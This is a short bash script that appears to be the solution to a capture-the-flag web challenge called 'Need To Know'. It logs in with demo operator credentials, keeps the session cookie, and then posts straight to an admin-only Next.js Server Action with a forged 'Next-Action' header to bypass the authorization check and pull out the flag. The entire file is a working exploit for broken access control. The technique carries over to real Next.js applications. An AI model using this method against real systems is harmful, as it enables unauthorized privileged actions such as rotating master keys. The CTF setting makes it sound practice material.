#!/usr/bin/env bash
# Need To Know (Web, 250) — curl solve
#
# Standalone version: logs in as the demo operator, keeps the session cookie,
# then calls the admin-only Next.js Server Action directly to dump the flag.
#
# Usage:  ./solve.sh            (defaults to the challenge host)
#         ./solve.sh https://HOST:PORT
set -euo pipefail

BASE="${1:-https://16.178.198.97:8445}"
JAR="$(mktemp)"
CURL="curl -sk -c $JAR -b $JAR"   # -k: the box uses a self-signed cert

# Admin-gated server action ID (recovered from the dashboard JS chunk).
ROTATE_MASTER_KEY='607f7769e56d192f55e330682d03024a29b94c9d'

echo "[*] Logging in as the demo operator (ops_demo)..."
# The login is itself a server action on "/"; submit the pre-filled demo creds.
# (If your instance differs, log in via the browser and reuse its cookie instead.)
$CURL -L "$BASE/" -o /dev/null
$CURL -L "$BASE/" \
  --data-urlencode 'username=ops_demo' \
  --data-urlencode 'password=ops_demo' \
  -o /dev/null || true

echo "[*] Calling admin-only rotateMasterKey as operator..."
RESP=$($CURL -X POST "$BASE/dashboard" \
  -H 'Accept: text/x-component' \
  -H "Next-Action: $ROTATE_MASTER_KEY" \
  -H 'Content-Type: text/plain;charset=UTF-8' \
  --data '[]')

echo "[*] Raw response:"
echo "$RESP"
echo
echo "[+] Flag:"
echo "$RESP" | grep -oE 'bypass\{[^}]*\}' || echo "    (not found — grab the session cookie from a logged-in browser and retry)"

rm -f "$JAR"
